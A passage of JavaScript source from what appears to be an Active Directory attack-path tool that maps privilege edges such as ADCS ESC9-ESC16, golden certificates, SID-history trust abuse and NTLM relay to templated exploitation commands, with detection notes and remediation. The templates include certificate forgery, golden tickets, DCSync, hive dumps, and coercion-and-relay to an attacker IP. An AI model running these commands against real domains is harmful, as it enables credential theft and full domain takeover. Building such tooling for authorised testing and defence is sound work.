      return `# Step 1: Request certificate (check template MinKeySize if 4096 is required)\n` +
        `certipy req -u '<user>@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '<ca_name>' -template '${tpl}'\n` +
        `# Step 2: Obtain TGT carrying ${stripDomain(tgtName)} privileges\n` +
        `certipy auth -pfx <user>.pfx -dc-ip <dc_ip>`;
    },
    windowsAbuse: ({ srcName, dom }) =>
      `# Enroll in the ESC13 template (Certify 2.0)\n` +
      `Certify.exe request --ca '<ca_fqdn>\\<ca>' --template '${stripDomain(srcName)}'\n` +
      pfxLoginWindows("<user>", dom),
    opsec: "Logs CA issuance Event IDs 4886/4887 and Kerberos PKINIT TGT Event ID 4768 with the linked group SID injected into the PAC.",
    remediation: "Remove msDS-OIDToGroupLink from the issuance policy OID or restrict Certificate-Enrollment permissions on the template.",
    references: ["SpecterOps Certified Pre-Owned: ESC13", "MITRE ATT&CK T1649"]
  },

  Enroll: {
    category: "ADCS",
    mitre: "T1649 (Certificate Template Enrollment)",
    summary: "Principal holds Certificate-Enrollment rights on the target template, allowing issuance under the template's EKU and SAN policy.",
    linuxAbuse: (ctx) => enrollLinux(ctx),
    windowsAbuse: (ctx) => enrollWindows(ctx),
    opsec: "Standard CA issuance Event IDs 4886 and 4887.",
    remediation: "Restrict Certificate-Enrollment ACEs to explicit security groups that require certificates.",
    references: ["BloodHound CE Edge: Enroll"]
  },

  MemberOf: {
    category: "Membership",
    mitre: "T1069 (Permission Group Membership)",
    summary: "Security group membership inheritance. All ACLs, privileges, and Tier-0 roles assigned to the target group apply to this principal.",
    linuxAbuse: ({ srcSam, tgtName, dom, tgtDom, dc }) => {
      const grp = plain(stripDomain(tgtName)).toUpperCase();
      if (grp === "BACKUP OPERATORS") {
        return `# Abusing SeBackupPrivilege on DC to dump SAM/SYSTEM/SECURITY or NTDS:\n` +
          `nxc smb ${dc}${nxcDomain({ dom, tgtDom })} -u '${srcSam}' -p '<pass>' -M backup_operator`;
      }
      if (grp === "REMOTE MANAGEMENT USERS") {
        return `# Connect over WinRM (TCP 5985):\n` +
          `evil-winrm -i ${dc} -u '${dom === tgtDom ? "" : `${dom}\\`}${srcSam}' -p '<pass>'`;
      }
      return `# Effective membership already present at logon:\n# ${srcSam} -> ${stripDomain(tgtName)} (no exploitation command required)`;
    },
    windowsAbuse: ({ tgtName }) => {
      const grp = plain(stripDomain(tgtName)).toUpperCase();
      if (grp === "BACKUP OPERATORS") {
        return `# Save SAM, SYSTEM, and SECURITY hives using SeBackupPrivilege\n` +
          `reg save HKLM\\SAM C:\\Temp\\sam.hiv\nreg save HKLM\\SYSTEM C:\\Temp\\sys.hiv\nreg save HKLM\\SECURITY C:\\Temp\\sec.hiv`;
      }
      if (grp === "REMOTE MANAGEMENT USERS") {
        return `# Connect over PowerShell Remoting (WinRM)\n` +
          `Enter-PSSession -ComputerName <dc_hostname>`;
      }
      return `# Inspect members and effective privileges of the target group\n` +
        `Get-DomainGroupMember -Identity '${stripDomain(tgtName)}' -Recurse`;
    },
    opsec: "Passive group inheritance evaluated during token generation at logon (no runtime modification noise).",
    remediation: "Apply least-privilege group scoping and remove non-Tier-0 users from nested privileged groups.",
    references: ["BloodHound CE Edge: MemberOf"]
  },

  GPLink: {
    category: "Group Policy",
    mitre: "T1484.001 (Group Policy Modification)",
    summary: "GPO is linked to the target OU or Domain. Anyone with write rights on the GPO gains code execution across all linked computers and users.",
    linuxAbuse: (ctx) => gpoLinux(ctx, ctx.srcKind === "GPO" ? stripDomain(ctx.srcName) : "<GPO name>"),
    windowsAbuse: (ctx) => gpoWindows(ctx.srcKind === "GPO" ? stripDomain(ctx.srcName) : "<GPO name>"),
    opsec: "Modifies SYSVOL GPT.ini & AD gPCFunctionalityVersion (Event ID 5136) followed by Group Policy execution on endpoints.",
    remediation: "Restrict GPO edit permissions strictly to Tier-0 administrators and enforce Protected OUs.",
    references: ["BloodHound CE Edge: GPLink", "MITRE ATT&CK T1484.001"]
  },

  GPOAppliesTo: {
    category: "Group Policy",
    mitre: "T1484.001 (Group Policy Modification)",
    summary: "The GPO applies to this protected account or computer. AdminSDHolder keeps OU permissions away from it, but not Group Policy, so anyone who can edit the GPO can run code as this user, or as SYSTEM on this computer.",
    linuxAbuse: (ctx) => gpoLinux(ctx, ctx.srcKind === "GPO" ? stripDomain(ctx.srcName) : "<GPO name>", ctx.tgtKind === "User"),
    windowsAbuse: (ctx) => gpoWindows(ctx.srcKind === "GPO" ? stripDomain(ctx.srcName) : "<GPO name>", ctx.tgtKind === "User"),
    opsec: "Changes the GPO in SYSVOL and its version in AD (Event ID 5136), followed by Group Policy execution on the endpoint.",
    remediation: "Let only Tier-0 administrators edit this GPO, or keep protected accounts in an OU whose GPOs only they can edit.",
    references: ["MITRE ATT&CK T1484.001"]
  },

  WriteGPLink: {
    category: "Group Policy",
    mitre: "T1484.001 (Group Policy Modification)",
    summary: "Principal can change the gPLink attribute of the target OU, domain root or AD site, so it can link a GPO it controls (or a fake GPO served from its own LDAP/SMB server, OUned-style). The linked GPO then runs on every computer and user in scope; on the domain root, the Domain Controllers OU or a site that holds a DC, that is Tier-0.",
    linuxAbuse: (ctx) => gpLinkLinux(ctx),
    windowsAbuse: (ctx) => gpLinkWindows(ctx),
    opsec: "gPLink change on the container (Event ID 5136), then Group Policy processing on every object in scope fetching the linked GPO.",
    remediation: "Remove 'Manage Group Policy links' (write gPLink) and generic write rights on the container from non-Tier-0 principals.",
    references: ["BloodHound CE Edge: WriteGPLink", "Synacktiv: OUned.py", "MITRE ATT&CK T1484.001"]
  },

  Contains: {
    category: "Group Policy",
    mitre: "AD Organizational Structure",
    summary: "OU container governs objects beneath it, inheriting linked GPO policy settings.",
    linuxAbuse: () => `# Passive organizational unit containment.`,
    windowsAbuse: ({ tgtName }) =>
      `# Inspect the organizational unit\n` +
      `Get-DomainOU -Identity '${stripDomain(tgtName)}'`,
    opsec: "Passive topology relationship.",
    remediation: "Ensure Tier-0 servers and admin accounts stay inside dedicated Tier-0 OUs.",
    references: ["BloodHound CE Edge: Contains"]
  },

  CreateChild: {
    category: "Access Control",
    mitre: "T1136.002 (Create Account: Domain Account)",
    summary: "Permits creating new child objects (such as computer accounts) under the target OU. It gives no control over objects already there, so attack paths do not follow it.",
    linuxAbuse: (ctx) =>
      `# Create a computer account under the OU\n` +
      `${login(ctx)} add computer '<new_pc>' '<new_pass>' --ou '${dnOf(ctx)}'\n` +
      `# Cleanup: remove the created computer object\n` +
      `${login(ctx)} remove object 'CN=<new_pc>,${dnOf(ctx)}'`,
    windowsAbuse: (ctx) =>
      `# Create a computer account under the OU\n` +
      `New-ADComputer -Name '<new_pc>' -Path '${dnOf(ctx)}'\n` +
      `# Cleanup: remove the created computer object\n` +
      `Remove-ADComputer -Identity '<new_pc>' -Confirm:$false`,
    opsec: "Generates Event ID 4741 (computer account created) and Event ID 5137 (directory service object created).",
    remediation: "Restrict CreateChild rights on organizational units strictly to Tier-0 administrators.",
    references: ["MITRE ATT&CK T1136.002"]
  },

  PasswordInFile: {
    category: "Credential Access",
    mitre: "T1552.001 (Credentials In Files)",
    summary: "A file on a network share that the source can read holds a password or hash for the target account. KeylineAD does not try it, so it may be out of date.",
    linuxAbuse: ({ srcSam, tgtName, dom, tgtDom, dc }) =>
      `# List readable shares, open the file from proof, then test the found credential\n` +
      `nxc smb ${dc} -d ${dom} -u '${srcSam}' -p '<pass>' --shares # open the file named in the proof, then check it: nxc smb ${dc} -d ${tgtDom} -u '${stripDomain(tgtName)}' -p '<found>'`,
    windowsAbuse: () =>
      `# Read the file named in the proof\n` +
      `Get-Content '<file named in the proof>'`,
    opsec: "Reading a file raises Event ID 5145 on the file server only when detailed file share auditing is on.",
    remediation: "Delete the file, change the account's password, and limit who can read the share.",
    references: ["MITRE ATT&CK T1552.001"]
  },

  ReadBitLockerRecovery: {
    category: "Credential Access",
    mitre: "T1552 (Unsecured Credentials)",
    summary: "Grants read access to AD-stored BitLocker recovery passwords (msFVE-RecoveryInformation) for the target computer.",
    linuxAbuse: ({ srcSam, dom, dc, tgtName }) =>
      `# Query AD-stored BitLocker recovery passwords\n` +
      `bloodyAD --host ${dc} -d ${dom} -u '${srcSam}' -p '<pass>' get search --filter '(objectClass=msFVE-RecoveryInformation)' --attr msFVE-RecoveryPassword # target ${stripDomain(tgtName)}`,
    windowsAbuse: ({ tgtName }) =>
      `# Query AD-stored BitLocker recovery passwords\n` +
      `Get-ADObject -Filter {objectClass -eq 'msFVE-RecoveryInformation'} -Properties msFVE-RecoveryPassword # host ${stripDomain(tgtName)}`,
    opsec: "Generates LDAP search traffic (or Event ID 4662 if SACL auditing is configured on msFVE-RecoveryInformation).",
    remediation: "Restrict ReadProperty on msFVE-RecoveryInformation objects and computer containers to Tier-0 administrators only.",
    references: ["MITRE ATT&CK T1552"]
  },

  SameForestTrust: {
    category: "Domain Trust",
    mitre: "T1484.002 (Domain Trust Modification / ExtraSids)",
    summary: "Intra-forest parent/child trust. Compromising a child domain allows forging Enterprise Admins (RID 519) ExtraSids into the forest root.",
    linuxAbuse: (ctx) =>
      `# Escalate from child domain to Enterprise Admins in the forest root\n` +
      `raiseChild.py '${partnerDomain(ctx)}/Administrator:<pass>'`,
    windowsAbuse: () =>
      `# Forge an inter-realm Golden Ticket with Enterprise Admins (RID 519) in ExtraSids\n` +
      `kerberos::golden /user:Administrator /domain:<child> /sid:<child_sid> /krbtgt:<child_krbtgt> /sids:<root_sid>-519 /ptt`,
    opsec: "Inter-realm TGT referral to the forest root DC (Event ID 4769 / unusual Enterprise Admins SID in child referral).",
    remediation: "Treat every child domain controller in an AD forest as Tier-0 equivalent and isolate administrative tiers.",
    references: ["MITRE ATT&CK T1484.002"]
  },

  SpoofSIDHistory: {
    category: "Domain Trust",
    mitre: "T1134.005 (SID-History Injection)",
    summary: "The trusting domain does not filter SIDs from this partner (external trust without quarantine, or a forest trust with TREAT_AS_EXTERNAL). Whoever controls the partner forges a ticket whose SID history carries a privileged SID of the trusting domain (RID 1000 or above across a forest trust).",
    linuxAbuse: (ctx) =>
      `# Forge a ticket carrying a privileged SID from the trusting domain\n` +
      `impacket-ticketer -domain ${partnerDomain(ctx)} -domain-sid <src_domain_sid> -aesKey <krbtgt_aes> -extra-sid <target_domain_sid>-<rid_ge_1000> <user>\n` +
      `# Use it against a host in the trusting domain\n` +
      `KRB5CCNAME='<user>.ccache' impacket-psexec -k -no-pass '${partnerDomain(ctx)}/<user>@<target_host_fqdn>'`,
    windowsAbuse: () =>
      `# Forge a ticket carrying a privileged SID via Mimikatz\n` +
      `kerberos::golden /user:<user> /domain:<src_domain> /sid:<src_sid> /krbtgt:<src_krbtgt> /sids:<target_sid>-<rid_ge_1000> /ptt\n` +
      `# Or with Rubeus\n` +
      `Rubeus.exe golden /aes256:<krbtgt_aes> /user:<user> /id:<user_rid> /domain:<src_domain> /sid:<src_sid> /sids:<target_sid>-<rid_ge_1000> /dc:<src_dc_fqdn> /nowrap /ptt`,
    opsec: "Cross-trust TGS requests carrying injected SID history values (Event ID 4769 on the trusting DC).",
    remediation: "Enable SID filtering (netdom trust /quarantine:yes for external trusts) and clear TREAT_AS_EXTERNAL / SID history on forest trusts (netdom trust /enablesidhistory:no).",
    references: ["MITRE ATT&CK T1134.005", "BloodHound edge: SpoofSIDHistory"]
  },

  AbuseTGTDelegation: {
    category: "Domain Trust",
    mitre: "T1558 (Steal or Forge Kerberos Tickets)",
    summary: "The partner trusts this domain and the trust allows TGT delegation (0x800). Whoever controls the partner coerces a DC of this domain to authenticate to an unconstrained-delegation host in the partner and keeps the DC's TGT.",
    linuxAbuse: () =>
      `# Terminal 1: Listen with the unconstrained host's keys\n` +
      `krbrelayx.py --krbsalt <PARTNER.DOMAIN>host<host> --krbpass <machine_pass>\n` +
      `# Terminal 2: Coerce the DC toward the unconstrained host\n` +
      `coercer coerce -t <dc_fqdn> -l <unconstrained_host_in_partner> -u '<user>' -p '<pass>' -d <user_domain>\n` +
      `# Or with the printer bug alone\n` +
      `printerbug.py '<user_domain>/<user>:<pass>@<dc_fqdn>' <unconstrained_host_in_partner>\n` +
      `# Step 3: DCSync using the captured DC TGT\n` +
      `KRB5CCNAME='<dc_tgt>.ccache' impacket-secretsdump -k -no-pass <dc_fqdn> -just-dc-ntlm`,
    windowsAbuse: () =>
      `# Terminal 1: Monitor for incoming DC TGTs, as an administrator on the unconstrained host\n` +
      `Rubeus.exe monitor /interval:5 /nowrap /targetuser:<dc_name$>\n` +
      `# Terminal 2: Coerce the DC toward the unconstrained host\n` +
      `SpoolSample.exe <dc_fqdn> <unconstrained_host>\n` +
      `# Step 3: Inject the captured DC TGT\n` +
      `Rubeus.exe ptt /ticket:<dc_tgt>\n` +
      `# Step 4: Replicate secrets with Mimikatz (DCSync)\n` +
      `lsadump::dcsync /domain:<this_domain> /user:krbtgt`,
    opsec: "Coercion RPC calls to the DC (MS-RPRN / MS-EFSR) and a DC TGT used from a host in another forest.",
    remediation: "Disable TGT delegation across the trust (netdom trust <trusting> /domain:<trusted> /EnableTGTDelegation:No) and put Tier-0 accounts in Protected Users.",
    references: ["Microsoft KB4490425", "BloodHound edge: AbuseTGTDelegation"]
  },

  GoldenCert: {
    category: "ADCS",
    mitre: "T1649 (Steal or Forge Authentication Certificates)",
    summary: "This computer hosts an Enterprise CA. Local admin on it can back up the CA's private key and forge a certificate for any account, which authenticates as that account until the CA certificate expires.",
    linuxAbuse: ({ dom, tgtDom }) =>
      `# Back up the CA certificate and private key\n` +
      `certipy ca -backup -ca '<CA name>' -u '<admin>@${dom}' -p '<pass>' -target <ca_host>\n` +
      `# Forge an Administrator certificate\n` +
      `certipy forge -ca-pfx '<CA name>.pfx' -upn 'administrator@${tgtDom}' -sid '<administrator_sid>'\n` +
      `# Log in with it\n` +
      `certipy auth -pfx administrator_forged.pfx -dc-ip <dc_ip>`,
    windowsAbuse: ({ tgtDom: dom }) =>
      `# On the CA host, as a local admin: export the CA certificate and private key\n` +
      `SharpDPAPI.exe certificates /machine\n` +
      `# Or with Certify 2.0\n` +
      `Certify.exe manage-self --dump-certs\n` +
      `# Forge an Administrator certificate with that PFX\n` +
      `Certify.exe forge --ca-cert <ca_pfx> --upn administrator --sid <administrator_sid>\n` +
      pfxLoginWindows("administrator", dom) + `\n` +
      `# Or with ForgeCert, and log in with the password it puts on the PFX\n` +
      `ForgeCert.exe --CaCertPath ca.pfx --CaCertPassword <pw> --Subject CN=User --SubjectAltName administrator@${dom} --NewCertPath admin.pfx --NewCertPassword <pfx_password>\n` +
      `Rubeus.exe asktgt /user:administrator /domain:${dom} /certificate:admin.pfx /password:<pfx_password> /getcredentials /show /ptt`,
    opsec: "No CA issuance event is logged for a forged certificate; watch for CA key backup and PKINIT logons with certificates the CA never issued.",
    remediation: "Treat CA servers as Tier-0: only Tier-0 admins may log on, and protect the CA key with an HSM.",
    references: ["SpecterOps Certified Pre-Owned: DPERSIST1", "BloodHound edge: GoldenCert"]
  },

  ESC9: {
    category: "ADCS",
    mitre: "T1649 (No Security Extension - ESC9)",
    summary: "The source holds GenericAll or GenericWrite over an account that can enroll in a template with CT_FLAG_NO_SECURITY_EXTENSION, and a DC is not in Full Enforcement. Setting that account's UPN to a Tier-0 name yields a certificate the DC maps to the Tier-0 account.",
    linuxAbuse: (ctx) => upnSwapLinux(ctx, "<template>"),
    windowsAbuse: (ctx) => upnSwapWindows(ctx, "<template>"),
    opsec: "UPN changes on the victim (Event ID 4738) followed by an issuance (4887) and a PKINIT logon (4768) as another account.",
    remediation: "Set StrongCertificateBindingEnforcement=2 on every DC, remove CT_FLAG_NO_SECURITY_EXTENSION, and remove the write right over the victim.",
    references: ["Certipy 4.0: ESC9 and ESC10", "MITRE ATT&CK T1649"]
  },

  ESC10: {
    category: "ADCS",
    mitre: "T1649 (Weak Certificate Mapping - ESC10)",
    summary: "A DC maps certificates by UPN without a strong binding (StrongCertificateBindingEnforcement=0, or the Schannel UPN mapping bit). Write access over any account that can enroll in a client-auth template becomes a certificate for a Tier-0 account.",
    linuxAbuse: ({ dom, tgtDom, homeDC: dc }) =>
      upnSwapLinux({ dom, tgtDom }, "User") + `\n` +
      `# If only the Schannel mapping is weak: clear the SPNs of a computer you control (note them first), give it a DC's DNS name, and enroll as it\n` +
      `bloodyAD -d ${dom} -u '<attacker>' -p '<pass>' --host ${dc} set object '<victim_computer$>' servicePrincipalName\n` +
      `certipy account update -u '<attacker>@${dom}' -p '<pass>' -dc-ip <dc_ip> -user '<victim_computer$>' -dns '<dc_fqdn>'\n` +
      `certipy req -u '<victim_computer$>@${dom}' -hashes ':<victim_nt>' -dc-ip <dc_ip> -ca '<ca>' -template Machine\n` +
      `# Then open an LDAP shell as that DC\n` +
      `certipy auth -pfx '<dc_name>.pfx' -dc-ip <dc_ip> -ldap-shell\n` +
      `# Cleanup: give the computer its own DNS name and SPNs back\n` +
      `certipy account update -u '<attacker>@${dom}' -p '<pass>' -dc-ip <dc_ip> -user '<victim_computer$>' -dns '<old_dns_name>'\n` +
      `bloodyAD -d ${dom} -u '<attacker>' -p '<pass>' --host ${dc} set object '<victim_computer$>' servicePrincipalName -v '<old_spn>'`,
    windowsAbuse: (ctx) => upnSwapWindows(ctx, "User"),
    opsec: "UPN changes on the victim (4738), then a certificate logon for a different account.",
    remediation: "Set StrongCertificateBindingEnforcement=2 and clear the UPN bit (0x4) from Schannel CertificateMappingMethods on every DC.",
    references: ["Certipy 4.0: ESC9 and ESC10", "Microsoft KB5014754"]
  },

  ESC16: {
    category: "ADCS",
    mitre: "T1649 (CA-wide Missing SID Extension - ESC16)",
    summary: "The CA leaves the SID security extension out of every certificate (DisableExtensionList) and a DC is not in Full Enforcement, so every client-auth template behaves like ESC9 for an attacker with write access over an account that can enroll.",
    linuxAbuse: (ctx) => upnSwapLinux(ctx, "User"),
    windowsAbuse: (ctx) => upnSwapWindows(ctx, "User"),
    opsec: "Issuance without szOID_NTDS_CA_SECURITY_EXT and a certificate logon for a different account.",
    remediation: "Remove 1.3.6.1.4.1.311.25.2 from the CA's DisableExtensionList and set StrongCertificateBindingEnforcement=2 on every DC.",
    references: ["Certipy 5: ESC16", "Microsoft KB5014754"]
  },

  CrossForestTrust: {
    category: "Domain Trust",
    mitre: "T1484.002 (Cross-Forest SID Filtering Bypass)",
    summary: "External or forest trust without SID filtering (QUARANTINED_DOMAIN disabled or TREAT_AS_EXTERNAL), enabling ExtraSids injection with RID >= 1000.",
    linuxAbuse: (ctx) =>
      `# Forge a ticket carrying a privileged SID from the trusting domain\n` +
      `impacket-ticketer -domain ${partnerDomain(ctx)} -domain-sid <src_domain_sid> -aesKey <krbtgt_aes> -extra-sid <target_domain_sid>-<rid_ge_1000> <user>\n` +
      `# Use it against a host in the trusting domain\n` +
      `KRB5CCNAME='<user>.ccache' impacket-psexec -k -no-pass '${partnerDomain(ctx)}/<user>@<target_host_fqdn>'`,
    windowsAbuse: () =>
      `# Forge a ticket carrying a privileged SID via Mimikatz\n` +
      `kerberos::golden /user:<user> /domain:<src_domain> /sid:<src_sid> /krbtgt:<src_krbtgt> /sids:<target_sid>-<rid_ge_1000> /ptt\n` +
      `# Or with Rubeus\n` +
      `Rubeus.exe golden /aes256:<krbtgt_aes> /user:<user> /id:<user_rid> /domain:<src_domain> /sid:<src_sid> /sids:<target_sid>-<rid_ge_1000> /dc:<src_dc_fqdn> /nowrap /ptt`,
    opsec: "Cross-forest TGS requests carrying injected RID >= 1000 SIDHistory values across the trust boundary.",
    remediation: "Disable TREAT_AS_EXTERNAL and SID history on the trust (netdom trust <trusting> /domain:<trusted> /enablesidhistory:no), or turn on quarantine for an external trust (/quarantine:yes).",
    references: ["MITRE ATT&CK T1484.002"]
  },

  AddSelf: {
    category: "ACL Abuse",
    mitre: "T1098 (Account Manipulation)",
    summary: "Principal holds ADS_RIGHT_DS_SELF (Self-Membership) on the target AD group, allowing it to add itself directly to the group.",
    linuxAbuse: (ctx) => memberLinux(ctx),
    windowsAbuse: (ctx) => memberWindows(ctx),
    opsec: "Generates Group Membership Change Event ID 4728 / 4732 (Security-Enabled Global/Universal/Local Group).",
    remediation: "Remove Self-Membership ACEs for untrusted principals on security groups.",
    references: ["BloodHound CE Edge: AddSelf"]
  },

  WriteAltSecurityIdentities: {
    category: "ADCS Escalation",
    mitre: "T1649 (Steal or Forge Authentication Certificates / ESC14)",
    summary: "Principal can modify altSecurityIdentities on the target user/computer (ESC14), letting an attacker map an attacker-controlled certificate directly to the victim account.",
    linuxAbuse: ({ srcSam, tgtName, tgtKind, dom, tgtDom, dc }) => {
      const tgt = tgtKind === "Computer" ? computerSam(tgtName) : stripDomain(tgtName);
      const me = `bloodyAD --host ${dc} -d ${dom} -u '${srcSam}' -p '<pass>'`;
      return `# Step 1: Get a certificate that holds no UPN, such as a computer certificate from the default Machine template\n` +
        `certipy req -u '<computer$>@${dom}' -p '<computer_pass>' -dc-ip <dc_ip> -ca '<ca>' -template Machine -out attacker\n` +
        `# Step 2: Read its SHA-1 thumbprint, in lower case without colons\n` +
        `openssl pkcs12 -in attacker.pfx -nokeys -passin pass: | openssl x509 -noout -fingerprint -sha1 | cut -d= -f2 | tr -d : | tr A-F a-f\n` +
        `# Step 3: Note the mappings the target has now (step 4 replaces them)\n` +
        `${me} get object '${tgt}' --attr altSecurityIdentities\n` +
        `# Step 4: Map your certificate to the target\n` +
        `${me} set object '${tgt}' altSecurityIdentities -v 'X509:<SHA1-PUKEY><thumbprint>'\n` +
        `# Step 5: Log in as the target with it\n` +
        `certipy auth -pfx attacker.pfx -username '${tgt}' -domain ${tgtDom} -dc-ip <dc_ip>\n` +
        `# Cleanup: remove the mapping (add -v with each old value if there were any)\n` +
        `${me} set object '${tgt}' altSecurityIdentities`;
    },
    windowsAbuse: ({ tgtName, tgtKind, tgtDom: dom }) => {
      const tgt = tgtKind === "Computer" ? computerSam(tgtName) : stripDomain(tgtName);
      const obj = `Get-ADObject -LDAPFilter '(sAMAccountName=${tgt})'`;
      return `# Step 1: As SYSTEM on a domain computer, get a computer certificate (Certify 2.0); it holds no UPN\n` +
        `Certify.exe request --ca '<ca_fqdn>\\<ca>' --template Machine --machine\n` +
        `# Step 2: Save the PFX it printed and read its SHA-1 thumbprint\n` +
        `[IO.File]::WriteAllBytes("$pwd\\attacker.pfx", [Convert]::FromBase64String('<pfx_base64>'))\n` +
        `(Get-PfxCertificate .\\attacker.pfx).Thumbprint.ToLower()\n` +
        `# Step 3: Map the certificate to the target\n` +
        `${obj} | Set-ADObject -Add @{altSecurityIdentities='X509:<SHA1-PUKEY><thumbprint>'}\n` +
        `# Step 4: Log in as the target with it\n` +
        `Rubeus.exe asktgt /user:${tgt} /domain:${dom} /certificate:attacker.pfx /getcredentials /show /ptt\n` +
        `# Cleanup: remove the mapping\n` +
        `${obj} | Set-ADObject -Remove @{altSecurityIdentities='X509:<SHA1-PUKEY><thumbprint>'}`;
    },
    opsec: "Logs Directory Service Changes Event ID 5136 modifying altSecurityIdentities plus Kerberos PKINIT Event ID 4768.",
    remediation: "Restrict WriteProperty(altSecurityIdentities) on user and computer objects and enforce StrongCertificateBindingEnforcement=2.",
    references: ["SpecterOps ADCS ESC14", "MITRE ATT&CK T1649"]
  },

  ESC11: {
    category: "ADCS Escalation",
    mitre: "T1649 (ADCS ICPR RPC Relay)",
    summary: "Enterprise CA ICPR RPC interface does not enforce IF_ENFORCEENCRYPTICERTREQUEST, enabling NTLM relay over MS-ICPR to enroll certificates on behalf of coerced hosts.",
    linuxAbuse: ({ tgtName }) => {
      const ca = stripDomain(tgtName);
      return `# Terminal 1: Start an RPC relay targeting CA '${ca}'\n` +
        `certipy relay -target 'rpc://<ca_host>' -ca '${ca}' -template DomainController\n` +
        `# Or with Impacket:\n` +
        `impacket-ntlmrelayx -t 'rpc://<ca_host>' -rpc-mode ICPR -icpr-ca-name '${ca}' -smb2support --template DomainController\n` +
        `# Terminal 2: Coerce a Domain Controller toward the relay\n` +
        `PetitPotam.py -u '<user>' -p '<pass>' <attacker_ip> <target_dc>\n` +
        `# Step 3: Log in as the DC with the certificate the relay saved\n` +
        `certipy auth -pfx '<dc_name>.pfx' -dc-ip <dc_ip>`;
    },
    windowsAbuse: ({ tgtName }) =>
      `# Audit InterfaceFlags on CA:\ncertutil -config '<ca_fqdn>\\${stripDomain(tgtName)}' -getreg CA\\InterfaceFlags`,
    opsec: "Coerced RPC authentication leaves CA certificate issuance logs (Event ID 4886/4887) and SMB/RPC coercion traffic.",
    remediation: "Enable IF_ENFORCEENCRYPTICERTREQUEST (0x200) on CA Config\\InterfaceFlags and restart the CertSvc service.",
    references: ["SpecterOps / Certipy ESC11", "MITRE ATT&CK T1649"]
  },

  OwnsLimitedRights: {
    category: "ACL Abuse",
    mitre: "T1222.001 (Owner Rights Limited by OWNER RIGHTS ACEs)",
    summary: "Principal owns the object, but OWNER RIGHTS (S-1-3-4) ACEs replace the owner's implicit READ_CONTROL and WRITE_DAC. The owner keeps only what those ACEs grant, listed in the evidence.",
    linuxAbuse: (ctx) =>
      `# Abuse the right the OWNER RIGHTS ACE grants (see evidence), e.g. WriteDacl:\n` +
      `${login(ctx)} add genericAll '${targetIdentity(ctx)}' '${ctx.srcSam}'\n` +
      `# Or with Impacket:\n` +
      `impacket-dacledit -action write -rights FullControl -principal '${ctx.srcSam}' ${impacketTargetFlag(ctx)} -dc-host ${ctx.dc} ${as(ctx)}\n` +
      `# Cleanup: remove the ACE you added\n` +
      `${login(ctx)} remove genericAll '${targetIdentity(ctx)}' '${ctx.srcSam}'\n` +
      `# Or with Impacket:\n` +
      `impacket-dacledit -action remove -rights FullControl -principal '${ctx.srcSam}' ${impacketTargetFlag(ctx)} -dc-host ${ctx.dc} ${as(ctx)}`,
    windowsAbuse: ({ tgtName }) =>
      `# Inspect OWNER RIGHTS ACEs on the object\n` +
      `(Get-Acl "AD:$((Get-ADObject -Filter {Name -eq '${stripDomain(tgtName)}'}).DistinguishedName)").Access | ? IdentityReference -like '*OWNER RIGHTS*'`,
    opsec: "Any DACL or attribute change logs Event ID 5136 / 4662.",
    remediation: "Narrow or remove the OWNER RIGHTS ACE and set a Tier-0 owner.",
    references: ["BloodHound CE Edge: OwnsLimitedRights"]
  },

  WriteOwnerLimitedRights: {
    category: "ACL Abuse",
    mitre: "T1222.001 (Take Ownership, Limited by OWNER RIGHTS)",
    summary: "Principal can take ownership of the object, but OWNER RIGHTS ACEs on it mean a new owner only gets what those ACEs grant (listed in the evidence), not full DACL control.",
    linuxAbuse: (ctx) => `${ownerLinux(ctx)}\n` +
      `# Then use the OWNER RIGHTS grant shown in the evidence. Cleanup: undo what you changed with it while you are still the owner. If you gave yourself full control:\n` +
      `${login(ctx)} remove genericAll '${targetIdentity(ctx)}' '${ctx.srcSam}'\n` +
      `# Cleanup: ${GIVE_BACK}\n${giveBackLinux(ctx)}`,
    windowsAbuse: (ctx) =>
      `${readOwnerWindows(ctx)}# Take ownership of the target object\n${ownerWindows(ctx, ctx.srcSam)}\n` +
      `# Then use the OWNER RIGHTS grant shown in the evidence. Cleanup: undo what you changed with it while you are still the owner. If you gave yourself full control:\n` +
      `Remove-DomainObjectAcl -TargetIdentity '${targetIdentity(ctx)}' -PrincipalIdentity '${ctx.srcSam}' -Rights All\n` +
      `# Cleanup: ${GIVE_BACK}\n${ownerWindows(ctx, "<original_owner>")}`,
    opsec: "Owner change logs Event ID 5136 (nTSecurityDescriptor).",
    remediation: "Remove WriteOwner from non-Tier-0 principals and narrow the OWNER RIGHTS ACE.",
    references: ["BloodHound CE Edge: WriteOwnerLimitedRights"]
  },

  CoerceAndRelayNTLMToSMB: {
    category: "NTLM Relay",
    mitre: "T1187 / T1557.001 (Coerce and Relay NTLM to SMB)",
    summary: "Any authenticated user can coerce a computer that is local admin on the target, then relay that machine account's NTLM authentication to the target's SMB service, which does not require signing.",
    linuxAbuse: ({ tgtName, tgtDom: dom }) => {
      const host = stripDomain(tgtName).toLowerCase();
      return `# Terminal 1: Relay to the target and keep the session open behind a SOCKS proxy\n` +
        `impacket-ntlmrelayx -t smb://${host} -smb2support -socks\n` +
        `# Terminal 2: coerce the computer named in the evidence\n` +
        `coercer coerce -t <coerced_host> -l <attacker_ip> -u '<user>' -p '<pass>' -d ${dom}\n` +
        `# Dump the target through that session, with the domain and name that ntlmrelayx lists for it\n` +
        `proxychains impacket-secretsdump -no-pass '<DOMAIN>/<coerced_host$>@${host}'`;
    },
    windowsAbuse: () =>
      `# Capture NTLM hashes on Windows (relay is usually run from Linux)\n` +
      `Inveigh / Farmer can capture; relay is usually run from Linux (ntlmrelayx).`,
    opsec: "Coercion RPC calls (EFSR/RPRN) on the coerced host and an admin SMB logon (Event ID 4624, logon type 3, NTLM) on the target from the attacker IP.",
    remediation: "Require SMB signing on the target and remove computer accounts from its local Administrators group.",
    references: ["BloodHound CE Edge: CoerceAndRelayNTLMToSMB"]
  },

  CoerceAndRelayNTLMToLDAP: {
    category: "NTLM Relay",
    mitre: "T1187 / T1557.001 (Coerce over WebDAV and Relay to LDAP)",
    summary: "The target runs the WebClient service, so it can be coerced to authenticate over HTTP (no signing), and a DC does not enforce LDAP signing. Relaying gives write access to the target's own computer object (RBCD or shadow credentials).",
    linuxAbuse: (ctx) => relayToLDAP(ctx, "ldap"),
    windowsAbuse: () =>
      `# Check WebClient service status on the target (relay runs from Linux)\n` +
      `Run the relay from Linux; on Windows, check WebClient with: sc.exe \\\\<host> query webclient`,
    opsec: "HTTP (WebDAV) authentication from the target to the attacker, then an LDAP modify of msDS-AllowedToActOnBehalfOfOtherIdentity (Event ID 5136).",
    remediation: "Enforce LDAP signing on every DC and disable WebClient where it is not needed.",
